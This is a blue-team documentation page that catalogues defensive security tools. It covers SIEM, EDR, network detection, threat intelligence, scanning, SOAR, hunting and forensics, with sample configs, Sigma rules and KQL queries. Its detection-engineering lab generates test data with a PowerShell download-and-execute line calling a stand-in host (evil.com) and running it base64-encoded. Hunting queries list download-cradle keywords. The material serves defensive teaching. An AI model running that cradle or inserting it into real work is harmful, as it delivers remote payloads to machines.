---
title: "Blue Team — Defensive Security Toolkit"
linkTitle: "Defensive Toolkit"
weight: 10
description: "Blue Team tools for detection, monitoring, incident response, and threat hunting. Organized by function: SIEM, EDR, network monitoring, vulnerability management, and automation."
---

Blue Teaming is **continuous defense** — detecting, responding to, and mitigating threats in real time. This section catalogs tools by defensive function with deployment guidance and detection engineering practices.

---

## Tool Categories by Defensive Function

```
┌────────────────────────────────────────────────────────────────────────────────┐
│                         BLUE TEAM OPERATIONAL STACK                            │
├────────────────────────────────────────────────────────────────────────────────┤
│                                                                                │
│  COLLECT → NORMALIZE → ENRICH → DETECT → INVESTIGATE → RESPOND → IMPROVE       │
│    │           │          │         │           │          │          │        │
│    ▼           ▼          ▼         ▼           ▼          ▼          ▼        │
│  Agents     Parsers    Threat    Rules/ML   Case       SOAR       Detection    │
│  Logs       ECS/OTEL   Intel     Sigma      Mgmt       Playbooks  Engineering  │
│  Netflow    CEF/LEEF   GeoIP     YARA       Timeline    Auto-      CI/CD       │
│  PCAP       JSON       ASN      MITRE       Hunting     Remediate  Testing     │
│                                                                                │
└────────────────────────────────────────────────────────────────────────────────┘
```

---

## 1. SIEM & Log Management

| Tool | Type | Strengths | Best For |
|------|------|-----------|----------|
| **Splunk Enterprise** | Commercial | SPL, ecosystem, scale | Large enterprise, compliance |
| **Elastic Stack (ELK)** | Open Core | KQL, ML, fleet, free tier | Cloud-native, cost-sensitive |
| **Microsoft Sentinel** | Cloud/SaaS | Azure/365 native, KQL, workbooks | Microsoft-heavy orgs |
| **Graylog** | Open Source | Simple, fast, REST API | Mid-size, structured logs |
| **Wazuh** | Open Source | Agent-based, FIM, compliance | Endpoint + log, PCI/DSS |
| **LogRhythm** | Commercial | UEBA, SOAR built-in | Integrated platform |
| **Cribl Stream** | Observability Pipeline | Route, reduce, enrich | Pre-SIEM processing |

### Data Models & Normalization
```yaml
# Elastic Common Schema (ECS) - Standard fields
@timestamp: "2024-01-15T10:30:45.123Z"
event:
  category: "process"
  action: "start"
  outcome: "success"
  dataset: "endpoint.process"
process:
  name: "powershell.exe"
  pid: 4521
  parent:
    name: "cmd.exe"
    pid: 3102
  command_line: "powershell -enc BASE64..."
user:
  name: "jdoe"
  domain: "CORP"
host:
  name: "WKSTN-001"
  ip: ["10.0.1.50"]
  os:
    name: "Windows 11 Enterprise"
    version: "22H2"
```

### Ingestion Pipeline (Cribl/Vector/Fluent Bit)
```yaml
# Vector.toml - High-performance pipeline
[sources.windows_event_logs]
type = "winlog"
channels = ["Security", "System", "Microsoft-Windows-Sysmon/Operational", "Microsoft-Windows-PowerShell/Operational"]

[transforms.parse_sysmon]
type = "remap"
inputs = ["windows_event_logs"]
source = '''
  .event_id = .EventID
  .channel = .Channel
  .provider = .Provider.Name
  .xml = .EventData
'''

[sinks.elasticsearch]
type = "elasticsearch"
inputs = ["parse_sysmon"]
endpoint = "https://elastic:9200"
index = "logs-sysmon-%Y.%m.%d"
healthcheck = true
```

---

## 2. Endpoint Detection & Response (EDR/XDR)

| Tool | Deployment | Key Features |
|------|------------|--------------|
| **CrowdStrike Falcon** | Cloud/SaaS | Lightweight agent, threat graph, managed hunting |
| **Microsoft Defender for Endpoint** | Cloud/SaaS | Windows native, ATP, auto-investigation |
| **SentinelOne** | Cloud/On-prem | Behavioral AI, rollback, ranger (network) |
| **Cortex XDR (Palo Alto)** | Cloud | Network + endpoint + cloud, analytics |
| **Elastic Defend** | Self-managed | Open, ECS-native, fleet-managed |
| **LimaCharlie** | Cloud/SaaS | Per-event pricing, Replay, D&R, open |
| **Velociraptor** | Open Source | Fast artifact collection, hunting, DFIR |
| **OSQuery** | Open Source | SQL interface, fleet-managed (FleetDM) |

### Sysmon Configuration (SwiftOnSecurity)
```xml
<!-- Sysmon 14+ config - Key events for detection -->
<Sysmon schemaversion="4.81">
  <EventFiltering>
    <!-- Process Create (Event ID 1) -->
    <RuleGroup name="Process Create">
      <ProcessCreate onmatch="include">
        <Image condition="is">C:\Windows\System32\wbem\WmiPrvSE.exe</Image>
        <Image condition="is">C:\Windows\System32\rundll32.exe</Image>
        <Image condition="is">C:\Windows\System32\regsvr32.exe</Image>
        <Image condition="is">C:\Windows\Microsoft.NET\Framework*\csc.exe</Image>
        <ParentImage condition="is">C:\Windows\System32\services.exe</ParentImage>
        <ParentImage condition="is">C:\Windows\System32\lsass.exe</ParentImage>
      </ProcessCreate>
    </RuleGroup>

    <!-- Network Connection (Event ID 3) -->
    <NetworkConnect onmatch="include">
      <Image condition="is">C:\Windows\System32\powershell.exe</Image>
      <Image condition="is">C:\Windows\System32\cmd.exe</Image>
      <Image condition="is">C:\Program Files\PowerShell\7\pwsh.exe</Image>
      <DestinationPort condition="bitmask">445</DestinationPort>
      <DestinationPort condition="bitmask">3389</DestinationPort>
    </NetworkConnect>

    <!-- File Creation (Event ID 11) -->
    <FileCreate onmatch="include">
      <TargetFilename condition="ends with">.exe</TargetFilename>
      <TargetFilename condition="ends with">.dll</TargetFilename>
      <TargetFilename condition="ends with">.ps1</TargetFilename>
      <TargetFilename condition="ends with">.bat</TargetFilename>
      <TargetFilename condition="ends with">.vbs</TargetFilename>
      <Image condition="is">C:\Windows\System32\rundll32.exe</Image>
      <Image condition="is">C:\Windows\System32\regsvr32.exe</Image>
    </FileCreate>

    <!-- Registry (Event ID 12-14) -->
    <RegistryEvent onmatch="include">
      <TargetObject condition="contains">\Run\</TargetObject>
      <TargetObject condition="contains">\RunOnce\</TargetObject>
      <TargetObject condition="contains">\Winlogon\</TargetObject>
      <TargetObject condition="contains">\Image File Execution Options\</TargetObject>
    </RegistryEvent>

    <!-- Pipe Creation (Event ID 17) -->
    <PipeEvent onmatch="include">
      <PipeName condition="contains">\msagent\</PipeName>
      <PipeName condition="contains">\ntsvcs\</PipeName>
    </PipeEvent>

    <!-- WMI (Event ID 19-20) -->
    <WmiEvent onmatch="include">
      <Consumer condition="contains">ActiveScriptEventConsumer</Consumer>
      <Consumer condition="contains">CommandLineEventConsumer</Consumer>
    </WmiEvent>
  </EventFiltering>
</Sysmon>
```

### Velociraptor Artifact Collection
```bash
# Hunt for LSASS access
velociraptor query "SELECT * FROM Artifact.Windows.Eventlogs.Sysmon() WHERE EventID = 10 AND TargetImage LIKE '%lsass%'"

# Find suspicious scheduled tasks
velociraptor query "SELECT * FROM Artifact.Windows.ScheduledTasks() WHERE Actions LIKE '%powershell%' OR Actions LIKE '%cmd%' OR Actions LIKE '%wscript%'"

# Collect full triage
velociraptor artifact collect --artifacts "Windows.KapeFiles.Targets" --output triage.zip
```

---

## 3. Network Detection & Response (NDR)

| Tool | Type | Strengths |
|------|------|-----------|
| **Zeek (Bro)** | Open Source | Protocol analysis, scripting, PCAP |
| **Suricata** | Open Source | IDS/IPS, NSM, multi-threaded, Lua |
| **Corelight** | Commercial | Zeek-based, managed, cloud |
| **ExtraHop** | Commercial | ML, decryption, cloud |
| **Darktrace** | Commercial | Self-learning AI, cloud |
| **Arkime (Moloch)** | Open Source | PCAP indexing, session search |
| **NetworkMiner** | Open Source | Forensics, file extraction |

### Zeek Scripts for Detection
```zeek
# local.zeek - Custom detection scripts
@load base/protocols/ssl
@load base/protocols/http
@load base/frameworks/notice

# Detect JA3S mismatches (possible MITM)
event ssl_established(c: connection) {
  if (c$ssl?$ja3s && c$ssl?$server_name) {
    local expected = lookup_ja3s(c$ssl$server_name);
    if (expected && c$ssl$ja3s != expected) {
      NOTICE([$note=SSL_JA3S_MISMATCH, $msg=fmt("JA3S mismatch for %s", c$ssl$server_name), $conn=c]);
    }
  }
}

# Detect long-lived connections (beaconing)
event connection_established(c: connection) {
  if (c$duration > 3600 && c$orig_bytes < 10000 && c$resp_bytes < 10000) {
    NOTICE([$note=LONG_LIVED_LOW_VOLUME, $msg=fmt("Possible beacon: %s:%d -> %s:%d", c$id$orig_h, c$id$orig_p, c$id$resp_h, c$id$resp_p), $conn=c]);
  }
}

# HTTP anomaly detection
event http_reply(c: connection, version: string, code: count, reason: string) {
  if (code == 404 && c$http?$uri && length(c$http$uri) > 200) {
    NOTICE([$note=HTTP_LONG_URI_404, $msg="Long URI in 404 response", $conn=c]);
  }
}
```

### Suricata Rules (ET Pro / Custom)
```yaml
# Custom rules - /etc/suricata/rules/local.rules
alert tls any any -> any any (msg:"SUSPICIOUS Self-signed cert to external"; tls.fingerprint; threshold:type both, track by_src, count 5, seconds 300; sid:1000001; rev:1; metadata:mitre_attack_tactic "Command and Control", mitre_attack_technique "T1573.001";)
alert dns any any -> any any (msg:"SUSPICIOUS DNS TXT record large"; dns.query.type:TXT; dns.txt_data; byte_test:1,>,200,0,relative; sid:1000002; rev:1; metadata:mitre_attack_tactic "Command and Control", mitre_attack_technique "T1071.004";)
alert http any any -> any any (msg:"SUSPICIOUS PowerShell user agent"; http.user_agent; content:"PowerShell"; http_client_body; content:"IEX"; sid:1000003; rev:1; metadata:mitre_attack_tactic "Execution", mitre_attack_technique "T1059.001";)
```

---

## 4. Threat Intelligence Platforms (TIP)

| Tool | Type | Integration |
|------|------|-------------|
| **MISP** | Open Source | STIX/TAXII, API, PyMISP |
| **OpenCTI** | Open Source | Graph-based, STIX2, connectors |
| **TheHive + Cortex** | Open Source | Case mgmt + analyzers/responders |
| **Intel 471 / Mandiant / CrowdStrike** | Commercial | Finished intel, actor profiles |
| **AlienVault OTX** | Free/Community | Pulses, API, OpenIOC |
| **Abuse.ch** | Free | URLhaus, SSLBL, Feodo Tracker |

### STIX/TAXII Integration
```python
# Python: Poll TAXII server for STIX bundles
from taxii2client.v21 import Server
import stix2

server = Server("https://cti.example.com/taxii/", user="api", password="key")
api_root = server.api_roots[0]
collection = api_root.collections[0]

# Get latest objects
bundle = collection.get_objects(added_after="2024-01-01T00:00:00Z")
for obj in bundle.objects:
    if obj.type == "indicator":
        # Convert to Sigma/Splunk/Elastic rule
        pattern = obj.pattern  # STIX pattern
        # e.g., "[file:hashes.'SHA-256' = 'abc123...']"
        create_detection_rule(obj.id, pattern)
```

---

## 5. Vulnerability Management

| Tool | Type | Scope |
|------|------|-------|
| **Tenable.io / Nessus** | Commercial | Network, web, cloud, containers |
| **Qualys VMDR** | Commercial | Cloud-native, patch integration |
| **Rapid7 InsightVM** | Commercial | Risk-based, attacker view |
| **OpenVAS / Greenbone** | Open Source | Network, SCAP, OVAL |
| **Trivy** | Open Source | Containers, filesystem, git, k8s |
| **Grype** | Open Source | Containers, SBOM-based |
| **Dependency-Check** | Open Source | SCA, OWASP, CPE matching |
| **OSV-Scanner** | Open Source | Go-based, OSV.dev database |

### Container Scanning Pipeline
```yaml
# GitLab CI - Trivy + Grype + Syft
stages:
  - scan
  - sbom

trivy_scan:
  stage: scan
  image: aquasec/trivy:latest
  script:
    - trivy image --severity HIGH,CRITICAL --exit-code 1 --format sarif --output trivy.sarif $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA
    - trivy fs --severity HIGH,CRITICAL --exit-code 1 .
  artifacts:
    reports:
      sast: trivy.sarif

grype_scan:
  stage: scan
  image: anchore/grype:latest
  script:
    - grype $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA -o json > grype.json
    - grype $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA -o table

syft_sbom:
  stage: sbom
  image: anchore/syft:latest
  script:
    - syft $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA -o spdx-json=sbom.spdx.json
    - syft $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA -o cyclonedx-json=sbom.cdx.json
  artifacts:
    paths: [sbom.spdx.json, sbom.cdx.json]
    expire_in: 30d
```

---

## 6. Security Orchestration, Automation & Response (SOAR)

| Tool | Type | Playbooks |
|------|------|-----------|
| **Splunk SOAR (Phantom)** | Commercial | Visual, 300+ apps |
| **Cortex XSOAR** | Commercial | ML, War Rooms, 600+ integrations |
| **Microsoft Sentinel + Logic Apps** | Cloud | Native Azure, KQL-driven |
| **Elastic Security + Watcher/ML** | Open Core | Native, ML jobs |
| **Shuffle** | Open Source | Visual, OpenAPI, cloud/self-hosted |
| **n8n** | Open Source | Workflow automation, 400+ nodes |
| **Tines** | Commercial | No-code, case mgmt, auto-remediation |

### Shuffle Playbook Example (Phishing Response)
```json
{
  "name": "Phishing Email Response",
  "description": "Auto-extract IOCs, block, notify, enrich",
  "start": "Get Email",
  "workflows": [
    {
      "name": "Get Email",
      "app": "Microsoft Graph",
      "action": "Get Email by ID",
      "next": "Extract IOCs"
    },
    {
      "name": "Extract IOCs",
      "app": "Custom Function",
      "action": "Extract URLs, IPs, Hashes, Domains",
      "next": "Enrich IOCs"
    },
    {
      "name": "Enrich IOCs",
      "app": "VirusTotal",
      "action": "URL/IP/Domain/File Reputation",
      "next": "Decision: Malicious?"
    },
    {
      "name": "Decision: Malicious?",
      "type": "condition",
      "condition": "any VT detection > 3",
      "next_true": "Block IOCs",
      "next_false": "Log & Close"
    },
    {
      "name": "Block IOCs",
      "app": "Palo Alto Firewall",
      "action": "Add to Block List",
      "next": "Create Case"
    },
    {
      "name": "Create Case",
      "app": "TheHive",
      "action": "Create Alert",
      "next": "Notify SOC"
    },
    {
      "name": "Notify SOC",
      "app": "Slack",
      "action": "Post to #soc-alerts",
      "next": "End"
    }
  ]
}
```

---

## 7. Threat Hunting

### Hunting Methodology (PEAK)
```
┌─────────────────────────────────────────────────────────────┐
│                    PEAK HUNTING FRAMEWORK                   │
├─────────────────────────────────────────────────────────────┤
│                                                             │
│     PREPARE   →   EXECUTE   →  ANALYZE    →  KNOWLEDGE      │
│  ┌──────────┐   ┌─────────┐   ┌─────────┐   ┌─────────┐     │
│  │Hypothesis│   │Query    │   │Triage   │   │Document │     │
│  │  (MITRE) │   │(KQL/    │   │Results  │   │Findings │     │
│  │  Scope   │   │ SPL/    │   │Cluster  │   │Create   │     │
│  │  Data    │   │ EQL)    │   │Context  │   │Rules    │     │
│  └──────────┘   └─────────┘   └─────────┘   └─────────┘     │
│      │              │               │             │         │
│      ▼              ▼               ▼             ▼         │
│    ATT&CK       Notebooks      Enrichment      Detection    │
│    Mapping      (Jupyter)      (VT, MISP)     Engineering   │
│                                                             │
└─────────────────────────────────────────────────────────────┘
```

### Hypothesis Examples
| # | Hypothesis | ATT&CK | Data Source | Query Pattern |
|---|------------|--------|-------------|---------------|
| 1 | Adversary using living-off-the-land binaries for execution | T1218 | Sysmon EID 1 | `Image:LOLBAS AND ParentImage:NOT_EXPECTED` |
| 2 | Kerberoasting activity against service accounts | T1558.003 | Security 4769 | `ServiceName:* AND TicketEncryption:0x17` |
| 3 | Suspicious scheduled task creation via COM | T1053.005 | Sysmon EID 1 + Registry | `Image:svchost.exe AND CommandLine:*Schedule.Service*` |
| 4 | DNS tunneling for C2 | T1071.004 | Zeek/DNS logs | `qtype:TXT AND length>200 AND entropy>3.5` |
| 5 | WMI lateral movement | T1047 | Sysmon EID 1, WMI 5860/5861 | `Image:WmiPrvSE.exe AND ParentImage:services.exe` |

### KQL Hunting Queries (Sentinel/Defender)
```kql
// LOLBAS execution
DeviceProcessEvents
| where InitiatingProcessFileName in~ ("wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "regasm.exe", "installutil.exe")
| where FileName !in~ ("wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "regasm.exe", "installutil.exe")
| project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine, FileName, ProcessCommandLine, AccountName
| top 100 by Timestamp desc

// Kerberoasting
SecurityEvent
| where EventID == 4769
| where TicketEncryptionType == 0x17  // RC4_HMAC_MD5
| where ServiceName has "@"
| summarize Count = count() by TargetUserName, ServiceName, IpAddress
| where Count > 10

// Suspicious PowerShell (encoded commands)
DeviceProcessEvents
| where FileName in~ ("powershell.exe", "pwsh.exe")
| where ProcessCommandLine has_any ("-enc", "-encodedcommand", "-e ", "FromBase64String", "Invoke-Expression", "IEX", "DownloadString", "DownloadFile")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine, InitiatingProcessFileName
| top 100 by Timestamp desc
```

---

## 8. Digital Forensics & Incident Response (DFIR)

| Tool | Purpose | Platform |
|------|---------|----------|
| **Velociraptor** | Fast collection, hunting | All |
| **KAPE** | Triage collection (Windows) | Windows |
| **Autopsy / TSK** | Disk forensics | All |
| **Volatility 3** | Memory forensics | All |
| **Rekall** | Memory forensics (legacy) | All |
| **Hayabusa** | Windows event log analysis | Windows/Linux |
| **Chainsaw** | Fast Sigma-based log analysis | All |
| **Plaso (log2timeline)** | Super timeline | All |
| **Redline** | Endpoint triage (FireEye) | Windows |

### KAPE Target Collection
```bash
# KAPE command line
kape.exe --tsource C --tdest D:\Collection --target "WindowsEvidenceCollection" --module "AutoRun,EventLogs,Registry,Prefetch,Amcache,SRUM,UsbDevices"

# Custom target for specific investigation
# !targets\Custom\LateralMovement.target
```

### Velociraptor DFIR
```vql
-- VQL: Collect full triage from endpoint
LET artifacts = SELECT * FROM Artifact.Windows.KapeFiles.Targets() WHERE Category IN ("EventLogs", "Registry", "FileSystem", "Memory", "Network")
SELECT * FROM foreach(row=artifacts, query=collect_client(client_id=row.ClientId, artifacts=row.Artifact))
```

---

## Blue Team Tooling Matrix

| Function | Primary (Enterprise) | Primary (Open Source) | Learning |
|----------|---------------------|----------------------|----------|
| **SIEM** | Splunk / Sentinel | Elastic / Wazuh / Graylog | Splunk Fundamentals, Elastic Observability |
| **EDR** | CrowdStrike / MDE | Elastic Defend / LimaCharlie / Velociraptor | MITRE ATT&CK Evaluations |
| **NDR** | Corelight / ExtraHop | Zeek / Suricata / Arkime | SANS SEC503, Zeek Week |
| **TIP** | Commercial feeds | MISP / OpenCTI / OTX | MISP Training, STIX/TAXII |
| **Vuln Mgmt** | Tenable / Qualys | OpenVAS / Trivy / Grype | Vuln Management lifecycle |
| **SOAR** | Splunk SOAR / XSOAR | Shuffle / n8n / Tines (trial) | Playbook development |
| **Hunting** | Sentinel / Elastic | Velociraptor / Chainsaw / Hayabusa | SANS FOR508, Threat Hunting |
| **DFIR** | Commercial suites | KAPE / Velociraptor / Volatility3 / Autopsy | SANS FOR500, DFIR.training |

---

## Practical Lab: Detection Engineering

### Scenario
Build detection for **T1059.001 - PowerShell Encoded Commands**

### Step 1: Generate Test Data
```powershell
# Benign
powershell -Command "Get-Process"

# Suspicious (encoded)
$cmd = "IEX (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$encoded = [Convert]::ToBase64String($bytes)
powershell -EncodedCommand $encoded
```

### Step 2: Sigma Rule
```yaml
# sigma/rules/windows/process_creation/powershell_encoded_command.yml
title: PowerShell Encoded Command Execution
id: d1a2b3c4-e5f6-7890-abcd-ef1234567890
status: test
description: Detects PowerShell execution with base64 encoded commands
author: OrchidLabs
date: 2024/01/15
references:
  - https://attack.mitre.org/techniques/T1059/001/
tags:
  - attack.execution
  - attack.t1059.001
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: 
      - '\powershell.exe'
      - '\pwsh.exe'
    CommandLine|contains:
      - '-enc'
      - '-encodedcommand'
      - '-e '
  condition: selection
falsepositives:
  - Legitimate administrative scripts using encoded commands
level: medium
```

### Step 3: Test & Tune
```bash
# Test with Chainsaw (fast Sigma runner)
chainsaw hunt -r sigma/rules/windows/process_creation/powershell_encoded_command.yml -s /var/log/sysmon/

# Test with Elastic (KQL)
# KQL translation available via sigma-cli: sigma convert -t elastic -f rule.yml
```

### Step 4: Deploy & Monitor
```yaml
# Elastic Detection Rule (via Fleet)
- rule:
    name: "PowerShell Encoded Command"
    index: "logs-endpoint.events.process-*"
    query: |
      process.name: ("powershell.exe" OR "pwsh.exe") AND
      process.command_line: ("-enc" OR "-encodedcommand" OR "-e ")
    severity: medium
    tags: ["MITRE", "T1059.001"]
    risk_score: 47
    actions:
      - type: "slack"
        channel: "#soc-alerts"
```

---

## Next Steps

- **[Red Team Tools →](/cybersecurity/red-team/tools/)** — Understand what you're detecting
- **[Purple Team →](/cybersecurity/purple-team/)** — Collaborative validation
- **[Fundamentals →](/cybersecurity/fundamentals/)** — Theory behind detections
- **[Security Distros →](/cybersecurity/distros/)** — Platforms with tooling pre-installed